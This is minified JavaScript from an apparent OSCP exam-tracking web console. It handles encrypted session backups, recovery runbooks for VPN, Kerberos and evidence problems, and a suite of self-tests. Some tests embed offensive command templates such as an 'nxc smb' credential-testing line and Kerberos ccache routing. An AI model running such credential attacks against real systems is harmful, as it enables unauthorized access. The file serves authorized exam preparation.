$('#v15SaveChain').onclick=()=>{const t=activeTarget();if(!t)return;const c=v15Chain(t);for(const k of V16_CHAIN_KEYS){const el=$('#v15Chain'+k[0].toUpperCase()+k.slice(1));c[k]=el.value.trim()}c.banked=$('#v15ChainBanked').checked;saveTargets();renderV16Chain();toast('Causal chain save ho gayi')};
$('#v15OpenReport').onclick=()=>{switchView('reportsView');renderReport()};

$('#v15RunBackupTest').onclick=async()=>{const f=$('#v15BackupTestFile').files[0],box=$('#v15BackupTestResult');if(!f){box.innerHTML='<div class="v15Issue p0">Backup JSON file chuno.</div>';return}try{assertImportFileSize(f,'Backup');let o=JSON.parse(await f.text());if(o?.ciphertext){const pass=$('#v15BackupTestPass').value;if(!pass)throw new Error('Encrypted backup: passphrase daalo');o=await decryptPayload(o,pass)}const r=v15BackupValidate(o);box.innerHTML=`<div class="v15Issue ${r.ok?'ok':'p0'}"><b>${r.ok?'PASS — backup decrypt/parse ho gaya aur schema usable hai':'FAIL — backup safely restorable nahi hai'}</b><div class="v15Tiny">${esc(JSON.stringify(r.stats||{}))}</div>${r.issues.map(x=>`<div>❌ ${esc(x)}</div>`).join('')}</div>`}catch(e){box.innerHTML=`<div class="v15Issue p0"><b>FAIL</b><div class="v15Tiny">${esc(e.message)}</div></div>`}};

/* V19 encryption label while retaining backward restore compatibility. */
const v15EncryptPayloadBase=encryptPayload;encryptPayload=async function(obj,pass){const x=await v15EncryptPayloadBase(obj,pass);x.format='OSCP-V19-AESGCM';x.app='OSCP-V19';return x};
const v15DecryptPayloadBase=decryptPayload;decryptPayload=async function(container,pass){if(container?.format==='OSCP-V19-AESGCM'||container?.format==='OSCP-V16-AESGCM'||container?.format==='OSCP-V15-AESGCM'){container={...container,format:'OSCP-V10-AESGCM'}}return v15DecryptPayloadBase(container,pass)};
$('#exportEncrypted').onclick=async()=>{const pass=$('#encPassphrase').value;if(pass.length<8){alert('Kam se kam 8 characters ka passphrase use karo.');return}try{const obj=await encryptPayload(sessionPayload($('#encIncludeSecrets').checked),pass);downloadText('oscp-encrypted-backup.json',JSON.stringify(obj,null,2),'application/json');markExternalBackup('encrypted session');toast('Encrypted backup export ho gaya')}catch(e){alert('Encryption fail ho gaya: '+e.message)}};

const V16_RUNBOOKS={
 'VPN / routing':`1. Confirm karo ki tun0 hai aur uska expected address hai.\n2. ip route aur exam subnet route check karo.\n3. Ek known target IP se test karo.\n4. VPN failure ko DNS failure se alag karo.\n5. Agar connectivity/target infrastructure toota hai, to timestamp + symptoms record karo aur turant proctor/support se sampark karo.\n6. Jab tak network layer prove na ho, attack hypothesis mat badlo.`,
 'Kerberos / AD auth':`1. Domain/DC sahi resolve karo.\n2. Attacker time DC se compare karo; clock skew theek karo.\n3. FQDN / realm / SPN spelling confirm karo.\n4. Credential format aur account scope confirm karo.\n5. 88/389/445 reachability confirm karo.\n6. Tools badalne se pehle ek minimal authentication check phir chalao.`,
 'Target badal gaya / revert':`1. Revert Ledger aur current target epoch check karo.\n2. Shell, tunnel, uploads, service/task edits aur temporary sessions ko stale samjho.\n3. Apne recorded steps se original foothold phir establish karo.\n4. Exact privilege/configuration prerequisite phir validate karo.\n5. Live state revalidated tabhi mark karo jab prove kar lo.\n6. Banked historical screenshots/proof evidence rehte hain; live-state assumptions nahi.`,
 'Tool achanak toot gaya':`1. Exact error/output inspect karo.\n2. Smart quotes/dashes/hidden characters sanitize karo.\n3. Local -h/--help aur --version chalao.\n4. IP/hostname/user/domain/LHOST aur route verify karo.\n5. Hypothesis strong rahe to EK alternate implementation/manual validation try karo.\n6. Dono implementations wahi prerequisite par fail hon to hypothesis kill/park karo.`,
 'Console / session failure':`1. Browser storage clear mat karo.\n2. Sabse naya encrypted/session backup bina restore kiye test karo.\n3. Autosnapshots aur Session Health inspect karo.\n4. Recovery se pehle jo readable current state hai use export karo.\n5. Restore tabhi karo jab backup integrity check confirm kare ki schema usable hai.\n6. Restore ke baad State Integrity Doctor aur Functional Self-Test chalao.`,
 'Evidence / report failure':`1. Jab passing points is evidence par depend hon to attack roko.\n2. Confirm karo ki proof interactive shell me original location se aaya.\n3. Confirm karo ki screenshot me target IP visible hai.\n4. Confirm karo ki proof value attack end se pehle submit hua tha.\n5. Asli evidence directory par evidence-file audit chalao.\n6. Reproduction gate aur Submission Gate chalao; archive contents verify karne ke liye 7z l use karo, upload-site MD5 ko local md5sum se compare karo, phir Submit File click karo.`
};
function renderV16Disaster(){const root=$('#v15DisasterButtons');root.innerHTML=Object.keys(V16_RUNBOOKS).map(k=>`<button class="btn v15RunbookBtn" data-runbook="${esc(k)}"><b>${esc(k)}</b><br><span class="tiny">Deterministic recovery kholo</span></button>`).join('');$$('.v15RunbookBtn').forEach(b=>b.onclick=()=>{$('#v15RunbookTitle').textContent=b.dataset.runbook;$('#v15Runbook').textContent=V16_RUNBOOKS[b.dataset.runbook]})}

/* V19 functional self-tests: pure/deterministic and restore global arrays after each test. */
const V16_SELF_TESTS=[
 ['Storage namespace backward-compatible rehta hai',()=>[STORE==='oscp_v16_',STORE]],
 ['Target upgrade reliability chain initialize karta hai',()=>{const t=upgradeV16Target({id:'x',status:{},signals:[],path:[],findings:[],timeline:[]});return[!!t.v15?.chain,'chain='+!!t.v15?.chain]}],
 ['Integrity duplicate target IDs pakadti hai',()=>{const x=v15StateIssuesFor({targets:[{id:'a',status:{},path:[],findings:[]},{id:'a',status:{},path:[],findings:[]}],credentials:[],evidenceVault:[],activeTargetId:'a'});return[x.some(i=>i.title==='Duplicate target IDs hain'),x.map(i=>i.title).join('|')]}],
 ['Integrity orphan credential pakadti hai',()=>{const x=v15StateIssuesFor({targets:[{id:'a',status:{},path:[],findings:[]}],credentials:[{user:'u',sourceTarget:'z'}],evidenceVault:[],activeTargetId:'a'});return[x.some(i=>i.title==='Orphan credential source hai'),x.map(i=>i.title).join('|')]}],
 ['Backup validator current session schema accept karta hai',()=>{const r=v15BackupValidate({app:'OSCP-V19',version:SESSION_SCHEMA_VERSION,targets:[{id:'a'}],credentials:[],activeTargetId:'a'});return[r.ok,JSON.stringify(r)]}],
 ['Timer elements boot par maujood hain',()=>{const m=window.__OSCP_TIMER_ELEMENTS_MISSING__||[];return[m.length===0,m.length?'missing hai: '+m.join(','):'saare maujood hain']}],
 ['Session payload wrapper fields round-trip karta hai',()=>{const p=sessionPayload(false),q=JSON.parse(JSON.stringify(p));const keys=['boardConfig','guardConfig','expertPrefs','freshnessState','preExamState','examClock','revertState','submissionState','adWinningSteps','linuxStrategyState','windowsStrategyState','examRuleLockState'];const missing=keys.filter(k=>!(k in q));return[missing.length===0,missing.length?'missing hai: '+missing.join(','):'all '+keys.length+' maujood hain']}],
 ['Backup validator orphan active target reject karta hai',()=>{const r=v15BackupValidate({version:SESSION_SCHEMA_VERSION,targets:[{id:'a'}],activeTargetId:'z'});return[!r.ok,r.issues.join('|')]}],
 ['Revert stale detector fire hota hai',()=>{const t=upgradeV16Target({id:'a',revertEpoch:2,status:{foothold:true},signals:[],path:[],findings:[],timeline:[],v15:{lastRevalidatedEpoch:1,liveStateStale:true}});return[v15StaleItems(t).length>0,v15StaleItems(t).join('|')]}],
 ['Revalidated target stale detector clear karta hai',()=>{const t=upgradeV16Target({id:'a',revertEpoch:2,status:{},signals:[],path:[],findings:[],timeline:[],v15:{lastRevalidatedEpoch:2,liveStateStale:false}});return[v15StaleItems(t).length===0,'stale='+v15StaleItems(t).length]}],
 ['Causal chain missing links report karti hai',()=>{const t=upgradeV16Target({id:'a',status:{},signals:[],path:[],findings:[],timeline:[],v15:{chain:{observation:'fact'}}});return[v15ChainChecks(t).filter(x=>!x.ok).length>=5,v15ChainChecks(t).map(x=>`${x.k}:${x.ok}`).join('|')]}],
 ['Evidence closure methodology se upar hai',()=>{const saved={targets,credentials,evidenceVault,activeTargetId};try{const t=upgradeV16Target({id:'a',ip:'1.2.3.4',role:'linux',status:{foothold:true},signals:['linux-shell'],path:[],findings:[],timeline:[],evidence:{}});targets=[t];credentials=[];evidenceVault=[];activeTargetId='a';const a=v15ScoreActions(t)[0];return[!!a&&a.score>=90,a?`${a.score}:${a.title}`:'none']}finally{targets=saved.targets;credentials=saved.credentials;evidenceVault=saved.evidenceVault;activeTargetId=saved.activeTargetId}}],
 ['Safe repair preview non-destructive hai',()=>{const before=JSON.stringify(targets),r=v15SafeRepairPreview();return[JSON.stringify(targets)===before,`preview=${r.length}`]}],
 ['Reproduction gate ko commands chahiye',()=>{const t=upgradeV16Target({id:'a',ip:'1.2.3.4',status:{foothold:true},signals:[],path:[],findings:[],timeline:[],report:{title:'x',foothold:'a long enough foothold description',privesc:'',commands:'',screens:'',remediation:''},journal:[],evidence:{}});return[v15ReproItems(t).some(x=>x.l.startsWith('Exact commands')&&!x.ok),v15ReproItems(t).map(x=>`${x.ok?'1':'0'}:${x.l}`).join('|')]}]
 ,['Screenshot filename target-specific aur sanitized hai',()=>{const x=captureFileName({host:'DC 01 / Lab'},'proof');return[/^DC-01-LAB_proof_\d{8}-\d{4}Z\.png$/.test(x),x]}] /* #909 contract: TARGET_kind_YYYYMMDD-HHMMZ.png (UTC stamp), not the old lowercase original-path name. */
 ,['Cross-target risk unbanked access detect karta hai',()=>{const saved={targets,credentials,autosnapshots};try{targets=[upgradeV16Target({id:'risk',ip:'10.10.10.8',status:{foothold:true},signals:[],path:[],findings:[],timeline:[],evidence:{}})];credentials=[];autosnapshots=[];const r=simpleRiskSummary();return[r.atRiskTargets.length===1&&r.lastSnapshot===0,`atRisk=${r.atRiskTargets.length}, snapshot=${r.lastSnapshot}`]}finally{targets=saved.targets;credentials=saved.credentials;autosnapshots=saved.autosnapshots}}]
 ,['Tool arsenal ki broad coverage hai',()=>[TOOL_ARSENAL.length>=65,`tools=${TOOL_ARSENAL.length}`]]
 ,['Tool arsenal IDs unique hain',()=>{const n=new Set(TOOL_ARSENAL.map(x=>x.id)).size;return[n===TOOL_ARSENAL.length,`unique=${n}/${TOOL_ARSENAL.length}`]}]
 ,['Tool cards me zaroori decision fields hain',()=>{const bad=TOOL_ARSENAL.filter(x=>!x.name||!x.category||!x.tier||!x.trigger||!x.command||!x.fallback);return[bad.length===0,bad.map(x=>x.id).join('|')||'complete']}]
 ,['Shell quoting hostile credential characters bacha ke rakhta hai',()=>{const raw="pa ss$!;'&()";const q=shQuote(raw);return[q.startsWith("'")&&q.endsWith("'")&&q.includes("'\"'\"'"),q]}]
 ,['Token kabhi password flags par route nahi hota',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'token',secret:'bearer'},'SMB',[`nxc smb 10.0.0.1 -u {U} -p {P}`]).join('\n');return[!out.includes(' -p ')&&out.includes('aam OS passwords nahi hote'),out]}]
 ,['SSH key note kabhi key path nahi samjha jata',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'SSH key',secret:'PRIVATE KEY MATERIAL'},'SSH',[`ssh {U}@10.0.0.1`]).join('\n');return[!out.includes('PRIVATE KEY MATERIAL')&&out.includes('asal key FILE ka path'),out]}]
 ,['ccache Kerberos-aware workflow par route hota hai',()=>{const out=credCommands({ip:'10.0.0.1'},{id:'x',user:'u',type:'ccache',secret:'/tmp/u.ccache'},'SMB',[`nxc smb 10.0.0.1 -u {U} -p {P}`]).join('\n');return[!out.includes(' -p ')&&out.includes('KRB5CCNAME'),out]}]
];
function runV16SelfTests(){const backTo=document.querySelector('.view.active')?.id||'simpleExamView';const rows=[];for(let i=0;i<V16_SELF_TESTS.length;i++){const [name,fn]=V16_SELF_TESTS[i];try{const [pass,observed]=fn();rows.push({i:i+1,name,pass:!!pass,observed:String(observed||'')})}catch(e){rows.push({i:i+1,name,pass:false,observed:e.name+': '+e.message})}}const pass=rows.filter(x=>x.pass).length,fail=rows.length-pass;window.__v15SelfTestSummary={total:rows.length,pass,fail,rows};
 /* Browser-smoke find (Dec 2026): the suite's own tests switch views —
    the command-builder routing test lands on commandsView, workbench
    tests on simpleExamView — so running the suite from the Self-Test
    view used to strand the user on simpleExamView (the nav sweep caught
    it: v15SelfTestView never became active). A diagnostic must not move
    the user: restore the entry view without adding history. The summary
    is already assigned above, so the v15 wrapper's once-per-load guard
    does not re-run the suite on the restore. */
 try{if(document.querySelector('.view.active')?.id!==backTo)switchView(backTo,{history:false})}catch(e){}$('#v15TestSummary').innerHTML=`<div><b>${rows.length}</b><br><span class="tiny">tests</span></div><div><b class="v15Pass">${pass}</b><br><span class="tiny">pass</span></div><div><b class="v15Fail">${fail}</b><br><span class="tiny">fail</span></div>`;$('#v15TestBody').innerHTML=rows.map(r=>`<tr><td>${r.i}</td><td><b>${esc(r.name)}</b></td><td>${esc(r.observed).slice(0,500)}</td><td class="${r.pass?'v15Pass':'v15Fail'}">${r.pass?'PASS':'FAIL'}</td></tr>`).join('');return window.__v15SelfTestSummary}
$('#runV16SelfTests').onclick=runV16SelfTests;

/* Session payload/restore final V19 wrapper. */
const v15SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v15SessionBase(includeSecrets);o.app='OSCP-V19';o.version=SESSION_SCHEMA_VERSION;o.ruleSnapshot=V16_RULE_VERIFIED;return o};
const v15RestoreBase=restoreV9Payload;restoreV9Payload=function(o){v15RestoreBase(o);targets=targets.map(upgradeV16Target);saveTargets();renderV16()};

/* Switch/render integration. */
const v15SwitchBase=switchView;switchView=function(id){v15SwitchBase(id);if(id==='v15ReliabilityView')renderV16Reliability();if(id==='v15ChainView')renderV16Chain();if(id==='v15DisasterView')renderV16Disaster();if(id==='v15SelfTestView'){
 /* #447: run the suite once per page load on first entry; always stamp the
   last-run time (the view used to show a stale PASS/FAIL). */
 try{
  if(!window.__v15SelfTestSummary)runV16SelfTests();
  window.__v15SelfTestRanAt=window.__v15SelfTestRanAt||Date.now();
  const s=window.__v15SelfTestSummary;
  let stamp=document.getElementById('v15TestLastRun');
  if(!stamp){
   stamp=document.createElement('div');stamp.id='v15TestLastRun';stamp.className='tiny muted';stamp.style.marginBottom='8px';
   const card=document.querySelector('#v15SelfTestView .card');if(card)card.prepend(stamp);
  }
  if(stamp)stamp.textContent=s?('Aakhri run: '+new Date(window.__v15SelfTestRanAt).toLocaleString()+' · '+s.pass+'/'+s.total+' pass'):'Abhi chala nahi — "Run self-test" dabao.';
 }catch(e){}
}};
const v15RenderRevertsBase=renderReverts;renderReverts=function(){v15RenderRevertsBase();renderV16Reliability()};

function scheduleInitialHeavyRenders(){
 const run=()=>setTimeout(()=>{renderAllV14();renderV16Disaster();renderV16();window.OSCP_INITIAL_RENDER_READY=true},120);
 if(document.readyState==='complete')run();else window.addEventListener('load',run,{once:true});
}
scheduleInitialHeavyRenders();

window.__OSCP_CORE_STAGE__='complete';